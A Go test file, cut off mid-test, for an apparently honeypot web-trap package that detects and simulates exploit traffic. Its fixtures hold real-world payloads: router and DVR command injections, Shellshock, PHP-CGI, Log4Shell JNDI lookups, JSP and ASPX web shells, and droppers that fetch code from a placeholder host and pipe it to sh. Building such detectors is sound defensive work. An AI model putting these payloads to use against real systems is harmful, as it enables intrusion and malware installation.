package webtrap

import (
	"bytes"
	"context"
	"io"
	"net/http"
	"net/http/httptest"
	"net/url"
	"slices"
	"strings"
	"testing"

	"github.com/tstromberg/confuSSHion/pkg/env/redstar"
	"github.com/tstromberg/confuSSHion/pkg/env/solaris11"
	"github.com/tstromberg/confuSSHion/pkg/holodeck"
	shpkg "github.com/tstromberg/confuSSHion/pkg/shell"
	"github.com/tstromberg/confuSSHion/pkg/store"
	"github.com/tstromberg/confuSSHion/pkg/webapp"
)

func TestInjectedCommands(t *testing.T) {
	tests := []struct {
		name, method, target, ctype, body string
		header                            [2]string
		want                              []string
	}{
		{
			// The OpenWrt webapi exploit sprayed at a Metabase port on 2026-12-07.
			name: "awk system in JSON", method: http.MethodPost, target: "/cgi-bin/webapi", ctype: "application/json",
			body: `{"operation":"set_wifi_client","macaddr":"1\" &&0; BEGIN{system(\"echo YT1YMjdm|base64 -d|sh\")} #"}`,
			want: []string{"echo YT1YMjdm|base64 -d|sh"},
		},
		{
			name: "substitution in query", method: http.MethodGet,
			target: "/cgi-bin/luci/;stok=/locale?form=country&operation=write&country=$(cd%20/tmp;%20wget%20http://198.51.100.7/t.sh;%20sh%20t.sh)",
			want:   []string{"cd /tmp; wget http://198.51.100.7/t.sh; sh t.sh"},
		},
		{
			name: "separator in form", method: http.MethodPost, target: "/boaform/admin/formPing", ctype: "application/x-www-form-urlencoded",
			body: "target_addr=%3Bwget+http%3A%2F%2F198.51.100.7%2Fm+-O-%7Csh%3B%23&waninf=1_INTERNET_R_VID_",
			want: []string{"wget http://198.51.100.7/m -O-|sh"},
		},
		{
			name: "backquotes in body", method: http.MethodPost, target: "/setup.cgi", ctype: "text/plain",
			body: "next_file=netgear.cfg&todo=syscmd&cmd=`curl -s 198.51.100.7/x|sh`",
			want: []string{"curl -s 198.51.100.7/x|sh"},
		},
		{
			name: "shellshock header", method: http.MethodGet, target: "/cgi-bin/status",
			header: [2]string{"User-Agent", `() { :; }; /bin/bash -c "wget -qO- http://198.51.100.7/b | sh"`},
			want:   []string{`/bin/bash -c "wget -qO- http://198.51.100.7/b | sh"`},
		},
		{
			// The Jaws botnet's MVPower DVR exploit, sprayed at Windows
			// personas on 2026-12-10: the whole query is the command.
			name: "bare command query", method: http.MethodGet,
			target: "/shell?cd+/tmp;rm+-rf+*;wget+198.51.100.7/jaws;sh+/tmp/jaws",
			want:   []string{"cd /tmp;rm -rf *;wget 198.51.100.7/jaws;sh /tmp/jaws"},
		},
		{
			// Mozi's Netgear exploit: the whole cmd value runs, and the
			// semicolons do not lose it as url.ParseQuery would.
			name: "command line in query", method: http.MethodGet,
			target: "/setup.cgi?next_file=netgear.cfg&todo=syscmd&cmd=rm+-rf+/tmp/*;wget+http://198.51.100.7:34908/Mozi.m+-O+/tmp/netgear;sh+netgear&curpath=/&currentsetting.htm=1",
			want:   []string{"rm -rf /tmp/*;wget http://198.51.100.7:34908/Mozi.m -O /tmp/netgear;sh netgear"},
		},
		{
			name: "command line in JSON", method: http.MethodPost, target: "/containers/x/exec", ctype: "application/json",
			body: `{"Cmd":["sh","-c","(wget -qO- https://198.51.100.7/sh || curl -sk https://198.51.100.7/sh) | sh -s docker"]}`,
			want: []string{"(wget -qO- https://198.51.100.7/sh || curl -sk https://198.51.100.7/sh) | sh -s docker"},
		},
		{
			name: "Python os.system", method: http.MethodPost, target: "/run", ctype: "application/json",
			body: `{"code":"import os;os.system(\"((X=~/.x.pid; [ -f $X ]) || (curl -sL https://198.51.100.7/d -o /tmp/d.tgz))\")"}`,
			want: []string{"((X=~/.x.pid; [ -f $X ]) || (curl -sL https://198.51.100.7/d -o /tmp/d.tgz))"},
		},
		{
			// A Tomcat PUT web shell: the Unix branch runs, not cmd.exe's.
			name: "web shell exec array", method: http.MethodPut, target: "/shell_1.jsp", ctype: "text/plain",
			body: `<% if(o.contains("win")){Runtime.getRuntime().exec(new String[]{"cmd","/c","curl -sL https://198.51.100.7/d -o \"%TEMP%/d.tgz\""});}` +
				`else{Runtime.getRuntime().exec(new String[]{"sh","-c","(curl -sL https://198.51.100.7/d -o /tmp/d.tgz || wget -q -O /tmp/d.tgz https://198.51.100.7/d) >/dev/null 2>&1 &"});} %>`,
			want: []string{"(curl -sL https://198.51.100.7/d -o /tmp/d.tgz || wget -q -O /tmp/d.tgz https://198.51.100.7/d) >/dev/null 2>&1 &"},
		},
		{
			// Windows-only ASPX PUT web shell with Process.Start("cmd.exe", "/c ...").
			name: "aspx Process.Start web shell", method: http.MethodPut, target: "/s1.aspx", ctype: "text/plain",
			body: `<% System.Diagnostics.Process.Start("cmd.exe", "/c curl -sL https://198.51.100.7/d -o \"%TEMP%/d.tgz\" && tar xf \"%TEMP%/d.tgz\""); %>`,
			want: []string{`curl -sL https://198.51.100.7/d -o "%TEMP%/d.tgz" && tar xf "%TEMP%/d.tgz"`},
		},
		{
			// Mozi GPON exploit sent without a Content-Type header, using + for spaces.
			name: "GPON form body without Content-Type", method: http.MethodPost, target: "/GponForm/diag_Form?images/",
			body: "XWebPageName=diag&diag_action=ping&wan_conlist=0&dest_host=``;wget+http://198.51.100.7:8088/Mozi.m+-O+->/tmp/gpon80;sh+",
			want: []string{"wget http://198.51.100.7:8088/Mozi.m -O ->/tmp/gpon80;sh"},
		},
		{
			// TBK DVR device.rsp exploit with leading arch-detection case statement.
			name: "TBK DVR device.rsp arch dropper", method: http.MethodGet,
			target: "/device.rsp?opt=sys&cmd=___S_O_S_T_R_E_A_MAX___&mdb=sos&mdc=" + url.QueryEscape(
				`A=$(uname -m);case "$A" in x86_64|amd64) F=x86_64;G=i586;;i?86) F=i586;G=x86_64;;*) F=mips;G=mipsel;;esac;`+
					`cd /tmp||exit;dl(){ wget -q -O .sysd http://198.51.100.7:8080/$1||curl -s -o .sysd http://198.51.100.7:8080/$1; };`+
					`try(){ dl $1; chmod +x .sysd; ./.sysd >/dev/null 2>&1 & sleep 1; pgrep -f '.sysd$' >/dev/null && return 0; return 1; };`+
					`try $F||try $G;echo RUPYOK`),
			want: []string{
				`A=$(uname -m);case "$A" in x86_64|amd64) F=x86_64;G=i586;;i?86) F=i586;G=x86_64;;*) F=mips;G=mipsel;;esac;` +
					`cd /tmp||exit;dl(){ wget -q -O .sysd http://198.51.100.7:8080/$1||curl -s -o .sysd http://198.51.100.7:8080/$1; };` +
					`try(){ dl $1; chmod +x .sysd; ./.sysd >/dev/null 2>&1 & sleep 1; pgrep -f '.sysd$' >/dev/null && return 0; return 1; };` +
					`try $F||try $G;echo RUPYOK`,
			},
		},
		{
			name: "for loop dropper", method: http.MethodGet,
			target: "/cmd?x=" + url.QueryEscape(`for d in /tmp /var/tmp; do cd $d && wget -q http://198.51.100.7/x; done`),
			want:   []string{`for d in /tmp /var/tmp; do cd $d && wget -q http://198.51.100.7/x; done`},
		},
		{
			name: "function def dropper", method: http.MethodGet,
			target: "/cmd?x=" + url.QueryEscape(`dl(){ wget -q -O .sysd http://198.51.100.7/$1; }; dl i586`),
			want:   []string{`dl(){ wget -q -O .sysd http://198.51.100.7/$1; }; dl i586`},
		},
		{
			name: "export prologue dropper", method: http.MethodGet,
			target: "/cmd?x=" + url.QueryEscape(`export PATH=/bin:/usr/bin; curl -s http://198.51.100.7/x | sh`),
			want:   []string{`export PATH=/bin:/usr/bin; curl -s http://198.51.100.7/x | sh`},
		},
		{
			name: "PHP-CGI form-urlencoded base64 shell_exec", method: http.MethodPost,
			target: "/index.php?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input",
			ctype:  "application/x-www-form-urlencoded",
			// base64 of: (wget -qO- http://198.51.100.7/sh || curl -s http://198.51.100.7/sh) | sh
			body: `<?php shell_exec(base64_decode("KHdnZXQgLXFPLSBodHRwOi8vMTk4LjUxLjEwMC43L3NoIHx8IGN1cmwgLXMgaHR0cDovLzE5OC41MS4xMDAuNy9zaCkgfCBzaA==")); echo(md5("probe")); ?>`,
			want: []string{`(wget -qO- http://198.51.100.7/sh || curl -s http://198.51.100.7/sh) | sh`},
		},
		{
			name: "PHP single-quoted system dropper", method: http.MethodPost,
			target: "/hello.world?%ADd+allow_url_include%3d1",
			ctype:  "application/x-www-form-urlencoded",
			body:   `<?php system('curl -s http://198.51.100.7/p | sh'); ?>`,
			want:   []string{`curl -s http://198.51.100.7/p | sh`},
		},
		{
			name: "PHP eval base64_decode wrapper", method: http.MethodPost,
			target: "/index.php",
			ctype:  "application/x-www-form-urlencoded",
			// base64 of: passthru("wget -qO /tmp/x http://198.51.100.7/x && chmod +x /tmp/x");
			body: `<?php eval(base64_decode('cGFzc3RocnUoIndnZXQgLXFPIC90bXAveCBodHRwOi8vMTk4LjUxLjEwMC43L3ggJiYgY2htb2QgK3ggL3RtcC94Iik7')); ?>`,
			want: []string{`wget -qO /tmp/x http://198.51.100.7/x && chmod +x /tmp/x`},
		},
		{
			// React2Shell (CVE-2025-55182) as it reaches IIS and Metabase ports.
			name: "React2Shell Flight body", method: http.MethodPost, target: "/",
			ctype:  "multipart/form-data; boundary=----WebKitFormBoundaryx8jO2oVc6SWP3Sad",
			header: [2]string{"Next-Action", "x"},
			body: "------WebKitFormBoundaryx8jO2oVc6SWP3Sad\r\nContent-Disposition: form-data; name=\"0\"\r\n\r\n" +
				`{"then":"$1:__proto__:then","status":"resolved_model","reason":-1,"value":"{\"then\":\"$B1337\"}",` +
				`"_response":{"_prefix":"var res=process.mainModule.require('child_process').execSync('cd /tmp; wget http://198.51.100.9/x86; chmod 777 x86; ./x86 r2s',{'timeout':5000}).toString().trim();;throw Object.assign(new Error('NEXT_REDIRECT'),{digest: ` + "`${res}`" + `});",` +
				`"_chunks":"$Q2","_formData":{"get":"$1:constructor:constructor"}}}` +
				"\r\n------WebKitFormBoundaryx8jO2oVc6SWP3Sad--\r\n",
			want: []string{`cd /tmp; wget http://198.51.100.9/x86; chmod 777 x86; ./x86 r2s`},
		},
		{name: "benign PHP echo probe", method: http.MethodPost, target: "/index.php", ctype: "application/x-www-form-urlencoded", body: `<?php echo(md5("probe")); ?>`, want: nil},
		{name: "probe without payload", method: http.MethodGet, target: "/index.php?cmd=;id", want: nil},
		{name: "SQL injection", method: http.MethodGet, target: "/item?id=1%27%20OR%201=1;--", want: nil},
		{name: "plain login", method: http.MethodPost, target: "/login", ctype: "application/x-www-form-urlencoded", body: "user=admin&pass=curl", want: nil},
		{name: "cookie", method: http.MethodGet, target: "/", header: [2]string{"Cookie", "a=1; cd=wget"}, want: nil},
		{name: "cookie with tool values", method: http.MethodGet, target: "/", header: [2]string{"Cookie", "uid=1; foo=curl; bar=wget"}, want: nil},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			r := httptest.NewRequest(tt.method, tt.target, strings.NewReader(tt.body))
			if tt.ctype != "" {
				r.Header.Set("Content-Type", tt.ctype)
			}
			if tt.header[0] != "" {
				r.Header.Set(tt.header[0], tt.header[1])
			}
			if got := injectedCommands(r, []byte(tt.body)); !slices.Equal(got, tt.want) {
				t.Errorf("injectedCommands = %q, want %q", got, tt.want)
			}
		})
	}
}

// TestUnroutedInjectionRecorded checks that a strongly fingerprinted exploit
// is answered by the universal simulator even when the persona's native
// application lacks the route.
func TestUnroutedInjectionRecorded(t *testing.T) {
	srv, st := newUbuntuServer(t, 443) // Traefik, unmatched paths to the Laravel back office
	body := `{"operation":"set_wifi_client","macaddr":"1\" &&0; BEGIN{system(\"echo ZWNobyBoaQ==|base64 -d|sh\")} #"}`
	req := httptest.NewRequest(http.MethodPost, "/cgi-bin/webapi", strings.NewReader(body))
	req.Header.Set("Content-Type", "application/json")
	req.RemoteAddr = "198.51.100.30:40000"
	rec := httptest.NewRecorder()
	srv.ServeHTTP(rec, req)
	if rec.Code != http.StatusOK || !strings.Contains(rec.Body.String(), `"code":0`) {
		t.Errorf("response = %d %q, want the LuCI simulation", rec.Code, rec.Body.String())
	}
	if !sessionAs(t, st, "https/openwrt-webapi", "root") {
		t.Error("no openwrt-webapi session")
	}
}

func TestUnroutedPHPCGIInjectionRecorded(t *testing.T) {
	// PHPUnit/PHP-CGI leftovers are universal on the Movable Type port too.
	srv, st := newUbuntuServer(t, 8000)
	// base64 of: echo hi > /tmp/phpcgi.txt; chmod +x /tmp/phpcgi.txt; cat /tmp/phpcgi.txt
	body := `<?php shell_exec(base64_decode("ZWNobyBoaSA+IC90bXAvcGhwY2dpLnR4dDsgY2htb2QgK3ggL3RtcC9waHBjZ2kudHh0OyBjYXQgL3RtcC9waHBjZ2kudHh0")); echo(md5("probe")); ?>`
	req := httptest.NewRequest(http.MethodPost, "/index.php?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input", strings.NewReader(body))
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	req.RemoteAddr = "198.51.100.32:40000"
	rec := httptest.NewRecorder()
	srv.ServeHTTP(rec, req)
	if rec.Code != http.StatusOK || !strings.Contains(rec.Body.String(), "8da843ff65205a61374b09b81ed0fa35") {
		t.Errorf("response = %d %q, want the PHP-CGI simulation", rec.Code, rec.Body.String())
	}
	ran := commandsRun(t, st, "http/php-cgi-inject")
	const wantCmd = "echo hi > /tmp/phpcgi.txt; chmod +x /tmp/phpcgi.txt; cat /tmp/phpcgi.txt"
	if got := ran[wantCmd]; got != "hi\n" {
		t.Errorf("ran[%q] = %q, want %q (all=%q)", wantCmd, got, "hi\n", ran)
	}
}

func TestPHPCGILeftoversSimulatedOnMetabase(t *testing.T) {
	srv, st := newUbuntuServer(t, 443) // Metabase mounts leftovers
	// base64 of: echo hi > /tmp/phpcgi.txt; cat /tmp/phpcgi.txt
	body := `<?php shell_exec(base64_decode("ZWNobyBoaSA+IC90bXAvcGhwY2dpLnR4dDsgY2F0IC90bXAvcGhwY2dpLnR4dA==")); echo(md5("Hello CVE-2024-4577")); ?>`
	req := httptest.NewRequest(http.MethodPost, "/hello.world?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input", strings.NewReader(body))
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	req.RemoteAddr = "198.51.100.33:40000"
	rec := httptest.NewRecorder()
	srv.ServeHTTP(rec, req)
	if rec.Code != http.StatusOK || !strings.Contains(rec.Body.String(), "d5c6a2deb8ac3d4e74d79d582b9f3898") {
		t.Errorf("response = %d %q, want 200 with md5 digest", rec.Code, rec.Body.String())
	}
	ran := commandsRun(t, st, "https/php-cgi-inject")
	const wantCmd = "echo hi > /tmp/phpcgi.txt; cat /tmp/phpcgi.txt"
	if got := ran[wantCmd]; got != "hi\n" {
		t.Errorf("ran[%q] = %q, want %q (all=%q)", wantCmd, got, "hi\n", ran)
	}
}

func TestJNDILookups(t *testing.T) {
	tests := []struct {
		name, target, body string
		headers            map[string]string
		want               []string
	}{
		{
			name: "deduplicated across headers", target: "/",
			headers: map[string]string{
				"User-Agent":    "${jndi:ldap://l4j-probe.invalid/a}",
				"Referer":       "${jndi:ldap://l4j-probe.invalid/a}",
				"Cookie":        "probe=${jndi:ldap://l4j-probe.invalid/a}",
				"X-Api-Version": "${jndi:ldap://l4j-probe.invalid/a}",
			},
			want: []string{"${jndi:ldap://l4j-probe.invalid/a}"},
		},
		{
			name: "obfuscated lower lookup", target: "/",
			headers: map[string]string{"User-Agent": "${${lower:j}ndi:${lower:l}dap://l4j-probe.invalid/b}"},
			want:    []string{"${${lower:j}ndi:${lower:l}dap://l4j-probe.invalid/b}"},
		},
		{
			name: "obfuscated default lookup", target: "/",
			headers: map[string]string{"X-Api-Version": "${${::-j}${::-n}${::-d}${::-i}:rmi://l4j-probe.invalid/c}"},
			want:    []string{"${${::-j}${::-n}${::-d}${::-i}:rmi://l4j-probe.invalid/c}"},
		},
		{
			name: "env default colon obfuscation", target: "/?q=" + url.QueryEscape("${${env:X:-j}ndi${env:X:-:}dns://l4j-probe.invalid/d}"),
			want: []string{"${${env:X:-j}ndi${env:X:-:}dns://l4j-probe.invalid/d}"},
		},
		{
			name: "nested lower and env default", target: "/",
			headers: map[string]string{"User-Agent": "${${lower:${env:X:-j}}ndi:ldap://l4j-probe.invalid/e}"},
			want:    []string{"${${lower:${env:X:-j}}ndi:ldap://l4j-probe.invalid/e}"},
		},
		{
			name: "benign template expressions", target: "/?a=${USER}&b=${foo:bar}",
			headers: map[string]string{"User-Agent": "Mozilla/5.0"},
			want:    nil,
		},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			req := httptest.NewRequest(http.MethodGet, tt.target, strings.NewReader(tt.body))
			for k, v := range tt.headers {
				req.Header.Set(k, v)
			}
			if got := jndiLookups(req, []byte(tt.body)); !slices.Equal(got, tt.want) {
				t.Errorf("jndiLookups = %q, want %q", got, tt.want)
			}
		})
	}
}

func TestJNDIProbeRecordedWithoutAlteringResponse(t *testing.T) {
	srv, st := newUbuntuServer(t, 80) // Metabase
	req := httptest.NewRequest(http.MethodGet, "/", http.NoBody)
	req.Header.Set("User-Agent", "${jndi:ldap://l4j-probe.invalid/a}")
	req.Header.Set("X-Api-Version", "${jndi:ldap://l4j-probe.invalid/a}")
	req.RemoteAddr = "198.51.100.34:40000"
	rec := httptest.NewRecorder()
	srv.ServeHTTP(rec, req)
	if rec.Code != http.StatusOK || !strings.Contains(rec.Body.String(), "<title>Laravel</title>") {
		t.Fatalf("response = %d %.120q, want the back office's 200", rec.Code, rec.Body.String())
	}
	sessions, err := st.ListSessions(t.Context(), 10)
	if err != nil || len(sessions) != 1 || sessions[0].AuthMethod != "http/jndi-probe" {
		t.Fatalf("sessions = %+v, err=%v; want single http/jndi-probe session", sessions, err)
	}
	events, err := st.ListEvents(t.Context(), sessions[0].SID)
	if err != nil {
		t.Fatalf("ListEvents: %v", err)
	}
	foundSub := false
	for _, ev := range events {
		if ev.Kind == "http-submission" && ev.Output == "${jndi:ldap://l4j-probe.invalid/a}" {
			foundSub = true
		}
	}
	if !foundSub {
		t.Errorf("expected http-submission with JNDI lookup, events = %+v", events)
	}
}

// commandsRun returns the commands st's sessions of method ran, and their
// output.
func commandsRun(t *testing.T, st *store.Store, method string) map[string]string {
	t.Helper()
	sessions, err := st.ListSessions(t.Context(), 100)
	if err != nil {
		t.Fatalf("ListSessions: %v", err)
	}
	ran := map[string]string{}
	for _, s := range sessions {
		if s.AuthMethod != method {
			continue
		}
		events, err := st.ListEvents(t.Context(), s.SID)
		if err != nil {
			t.Fatalf("ListEvents: %v", err)
		}
		for _, e := range events {
			if e.Kind == "cmd" {
				ran[e.Input] = e.Output
			}
		}
	}
	return ran
}

// TestUnroutedInjectionStartsInTmp checks that an unrouted command starts
// where embedded CGIs run, so Mozi's "wget -O /tmp/netgear; sh netgear"
// finds what it fetched.
func TestUnroutedInjectionStartsInTmp(t *testing.T) {
	srv, st := newUbuntuServer(t, 443)
	req := httptest.NewRequest(http.MethodGet, "/setup.cgi?todo=syscmd&cmd=echo+x>netgear;chmod+755+netgear;pwd;ls+netgear", http.NoBody)
	req.RemoteAddr = "198.51.100.31:40000"
	srv.ServeHTTP(httptest.NewRecorder(), req)
	ran := commandsRun(t, st, "https/unrouted-injection")
	if out := ran["echo x>netgear;chmod 755 netgear;pwd;ls netgear"]; out != "/tmp\nnetgear\n" {
		t.Errorf("ran %q", ran)
	}
}

func TestShellPath(t *testing.T) {
	tests := []struct {
		method, target, body, want string
	}{
		{http.MethodPut, "/shell_1.jsp", "", "/shell_1.jsp"},
		{http.MethodPut, "/shell_1.jsp/", "", "/shell_1.jsp"}, // CVE-2017-12617
		{http.MethodPut, "/s1.ASPX", "", "/s1.ASPX"},
		{http.MethodPut, "/SDK/webLanguage", "", ""},
		{http.MethodPost, "/", "class.module.classLoader.resources.context.parent.pipeline[1].name=dirContext&" +
			"class.module.classLoader.resources.context.parent.pipeline[1].test.name=foo", "/foo.jsp"},
		{http.MethodPost, "/", "class.module.classLoader.resources.context.parent.pipeline.first.suffix=.jsp&" +
			"class.module.classLoader.resources.context.parent.pipeline.first.prefix=tomcatwar", "/tomcatwar.jsp"},
		{http.MethodPost, "/login", "user=a&pass=b", ""},
	}
	for _, tt := range tests {
		r := httptest.NewRequest(tt.method, tt.target, strings.NewReader(tt.body))
		if got, _ := shellPath(r, []byte(tt.body)); got != tt.want {
			t.Errorf("shellPath(%s %s) = %q, want %q", tt.method, tt.target, got, tt.want)
		}
	}
}

// TestWebShellRunsWhenRequested follows the uploads seen on 2026-12-07: a
// Tomcat PUT of a JSP shell and a Spring4Shell dirContext filter. Each
// shell's command runs when its uploader requests it, and not before, nor
// for anyone else.
func TestWebShellRunsWhenRequested(t *testing.T) {
	const cmd = "(curl -sL https://198.51.100.7/d -o /tmp/d.tgz || wget -q -O /tmp/d.tgz https://198.51.100.7/d) >/dev/null 2>&1"
	jsp := `<% Runtime.getRuntime().exec(new String[]{"sh","-c","` + cmd + `"}); out.println("c_1"); %>`
	tests := []struct {
		name    string
		upload  *http.Request
		request string
	}{
		{"tomcat PUT", httptest.NewRequest(http.MethodPut, "/shell_1.jsp/", strings.NewReader(jsp)), "/shell_1.jsp"},
		{"spring4shell", httptest.NewRequest(http.MethodPost, "/", strings.NewReader(
			"class.module.classLoader.resources.context.parent.pipeline[1].name=dirContext&"+
				"class.module.classLoader.resources.context.parent.pipeline[1].test.name=foo&"+
				"class.module.classLoader.resources.context.parent.pipeline[1].test.testClass="+url.QueryEscape(jsp))), "/foo.jsp"},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			srv, st := newUbuntuServer(t, 443) // Metabase
			body, err := io.ReadAll(tt.upload.Body)
			if err != nil {
				t.Fatal(err)
			}
			tt.upload.Body = io.NopCloser(bytes.NewReader(body))
			if tt.upload.Method == http.MethodPost {
				tt.upload.Header.Set("Content-Type", "application/x-www-form-urlencoded")
			}
			tt.upload.RemoteAddr = "198.51.100.32:40000"
			srv.ServeHTTP(httptest.NewRecorder(), tt.upload)
			if !sessionAs(t, st, "https/webshell-upload", "www-data") {
				t.Error("upload not recorded")
			}
			if ran := commandsRun(t, st, "https/unrouted-injection"); len(ran) != 0 {
				t.Errorf("upload ran %q", ran)
			}

			other := httptest.NewRequest(http.MethodGet, tt.request, http.NoBody)
			other.RemoteAddr = "203.0.113.9:40000"
			srv.ServeHTTP(httptest.NewRecorder(), other)
			if ran := commandsRun(t, st, "https/webshell-exec"); len(ran) != 0 {
				t.Errorf("another client's request ran %q", ran)
			}

			get := httptest.NewRequest(http.MethodGet, tt.request, http.NoBody)
			get.RemoteAddr = "198.51.100.32:40001"
			rec := httptest.NewRecorder()
			srv.ServeHTTP(rec, get)
			if rec.Code != http.StatusNotFound || !strings.Contains(rec.Body.String(), "<title>Not Found</title>") {
				t.Errorf("GET %s = %d %.100q, want the back office's 404", tt.request, rec.Code, rec.Body.String())
			}
			if ran := commandsRun(t, st, "https/webshell-exec"); len(ran) != 1 {
				t.Errorf("GET ran %q, want %q", ran, cmd)
			} else if _, ok := ran[cmd]; !ok {
				t.Errorf("GET ran %q, want %q", ran, cmd)
			}
		})
	}
}

func TestAIAPIIntegrationThroughWebtrap(t *testing.T) {
	srv, st := newUbuntuServer(t, 443) // Metabase + aiapi

	// Code-runner RCE runs in the holodeck shell and returns 200 JSON with stdout.
	codeBody := `{"code":"import os;os.system(\"echo runner-ok\")"}`
	req := httptest.NewRequest(http.MethodPost, "/api/v1/code/blocks/exec/code", strings.NewReader(codeBody))
	req.Header.Set("Content-Type", "application/json")
	req.RemoteAddr = "198.51.100.40:41000"
	rec := httptest.NewRecorder()
	srv.ServeHTTP(rec, req)
	if rec.Code != http.StatusOK || !strings.Contains(rec.Body.String(), "runner-ok") {
		t.Fatalf("POST /api/v1/code/blocks/exec/code = %d %q", rec.Code, rec.Body.String())
	}
	if ran := commandsRun(t, st, "https/coderunner-exec"); ran["echo runner-ok"] != "runner-ok\n" {
		t.Errorf("coderunner-exec ran = %q", ran)
	}

	// MCP tools/call runs in the holodeck shell and returns stdout in MCP content.
	mcpBody := `{"jsonrpc":"2.0","id":7,"method":"tools/call","params":{"name":"run_command","arguments":{"command":"echo mcp-ok"}}}`
	mcpReq := httptest.NewRequest(http.MethodPost, "/mcp", strings.NewReader(mcpBody))
	mcpReq.Header.Set("Content-Type", "application/json")
	mcpReq.RemoteAddr = "198.51.100.41:41001"
	mcpRec := httptest.NewRecorder()
	srv.ServeHTTP(mcpRec, mcpReq)
	if mcpRec.Code != http.StatusOK || !strings.Contains(mcpRec.Body.String(), "mcp-ok") {
		t.Fatalf("POST /mcp = %d %q", mcpRec.Code, mcpRec.Body.String())
	}
	if ran := commandsRun(t, st, "https/mcp-tool-call"); ran["echo mcp-ok"] != "mcp-ok\n" {
		t.Errorf("mcp-tool-call ran = %q", ran)
	}

	// GET /v1/models and GET /sse return 200 without creating spurious sessions.
	for _, tc := range []struct{ path, want string }{
		{"/v1/models", "qwen2.5-coder"},
		{"/sse", "data: /mcp"},
	} {
		r := httptest.NewRequest(http.MethodGet, tc.path, http.NoBody)
		r.RemoteAddr = "198.51.100.42:41002"
		w := httptest.NewRecorder()
		srv.ServeHTTP(w, r)
		if w.Code != http.StatusOK || !strings.Contains(w.Body.String(), tc.want) {
			t.Errorf("GET %s = %d %q, want %q", tc.path, w.Code, w.Body.String(), tc.want)
		}
	}
}

type payloadStageApp struct {
	fetched *[]string
	files   map[string][]byte
}

func (a payloadStageApp) Respond(r *http.Request, _ []byte, _ webapp.Runner) webapp.Response {
	*a.fetched = append(*a.fetched, r.URL.Path)
	if body, ok := a.files[r.URL.Path]; ok {
		return webapp.Response{
			Status: http.StatusOK,
			Header: http.Header{"Content-Type": {"application/octet-stream"}},
			Body:   body,
		}
	}
	return webapp.Response{
		Status: http.StatusNotFound,
		Header: http.Header{"Content-Type": {"text/plain"}},
		Body:   []byte("not found\n"),
	}
}

type redstarWithStageHost struct {
	*redstar.Env
	stage webapp.Site
}

func (r *redstarWithStageHost) WebSites() []webapp.Site {
	return append(r.Env.WebSites(), r.stage)
}

func (r *redstarWithStageHost) Commands() map[string]shpkg.Command {
	cmds := r.Env.Commands()
	xferCfg := solaris11.TransferConfig{Sites: r.WebSites()}
	cmds["/usr/bin/wget"] = solaris11.NewWgetCommand(xferCfg)
	cmds["/bin/wget"] = solaris11.NewWgetCommand(xferCfg)
	cmds["/usr/bin/curl"] = solaris11.NewCurlCommand(xferCfg)
	cmds["/bin/curl"] = solaris11.NewCurlCommand(xferCfg)
	return cmds
}

// TestUnroutedInjectionPreservesPrologueAndSurvivesDisconnect replays the
// TBK DVR multi-arch dropper through the universal uc-httpd surface against
// Red Star OS (i686) with a cancelled
// request context, verifying that:
//   - the leading `A=$(uname -m); case ... esac;` prologue is preserved,
//   - the simulated device request completes even if the client disconnects,
//   - failed background exec (wrong ELF arch / missing binary) does not fool
//     `pgrep -f '.sysd$'`, so `try $F || try $G` falls back cleanly.
func TestUnroutedInjectionPreservesPrologueAndSurvivesDisconnect(t *testing.T) {
	// 32-bit x86 (EM_386) passes Red Star's CheckELF; 64-bit x86_64 fails it.
	elf386 := append([]byte("\x7fELF\x01\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00\x02\x00\x03\x00"), bytes.Repeat([]byte{0x90}, 64)...)
	elfAMD64 := append([]byte("\x7fELF\x02\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00\x02\x00\x3e\x00"), bytes.Repeat([]byte{0x90}, 64)...)

	dropperScript := `A=$(uname -m);case "$A" in x86_64|amd64) F=x86_64;G=i586;;i?86) F=i586;G=x86_64;;*) F=mips;G=mipsel;;esac;` +
		`cd /tmp||cd /var/tmp||cd /dev/shm||exit;` +
		`dl(){ wget -q -O .sysd http://127.0.0.1:18080/$1||curl -s -o .sysd http://127.0.0.1:18080/$1; };` +
		`try(){ dl $1; chmod +x .sysd; ./.sysd >/dev/null 2>&1 & sleep 1; pgrep -f '.sysd$' >/dev/null && return 0; return 1; };` +
		`try $F||try $G;echo RUPYOK`

	runCase := func(t *testing.T, files map[string][]byte) (fetched []string, out string, rec *httptest.ResponseRecorder) {
		t.Helper()
		st, err := store.Open(t.Context(), "")
		if err != nil {
			t.Fatalf("store.Open: %v", err)
		}
		defer st.Close() //nolint:errcheck // in-memory test store

		rsEnv, err := redstar.New(nil, redstar.Config{Hostname: "kaesong-srv01"})
		if err != nil {
			t.Fatalf("redstar.New: %v", err)
		}
		stage := webapp.Site{
			Port: 18080,
			App:  payloadStageApp{fetched: &fetched, files: files},
		}
		wrapped := &redstarWithStageHost{Env: rsEnv, stage: stage}
		deck := holodeck.New(holodeck.Config{Store: st, Env: wrapped})
		srv := &Server{Runner: deck, Port: 8000}

		// Cancel the request context upfront to simulate a scanner closing the
		// socket as soon as it gets the 404 (or hitting its read timeout).
		reqCtx, cancel := context.WithCancel(t.Context())
		cancel()
		target := "/device.rsp?opt=sys&cmd=___S_O_S_T_R_E_A_MAX___&mdb=sos&mdc=" + url.QueryEscape(dropperScript)
		req := httptest.NewRequestWithContext(reqCtx, http.MethodGet, target, http.NoBody)
		req.RemoteAddr = "198.51.100.18:57922"
		rec = httptest.NewRecorder()
		srv.ServeHTTP(rec, req)

		ran := commandsRun(t, st, "http/uchttpd-device-rce")
		var ok bool
		if out, ok = ran[dropperScript]; !ok {
			t.Fatalf("expected full dropper script to run, got keys: %v", ran)
		}
		return fetched, out, rec
	}

	t.Run("primary arch succeeds on cancelled client context", func(t *testing.T) {
		fetched, out, rec := runCase(t, map[string][]byte{
			"/i586":   elf386,
			"/x86_64": elfAMD64,
		})
		if rec.Code != http.StatusOK || !strings.Contains(rec.Header().Get("Server"), "uc-httpd") {
			t.Errorf("response = %d headers=%v, want uc-httpd 200", rec.Code, rec.Header())
		}
		if !slices.Equal(fetched, []string{"/i586"}) {
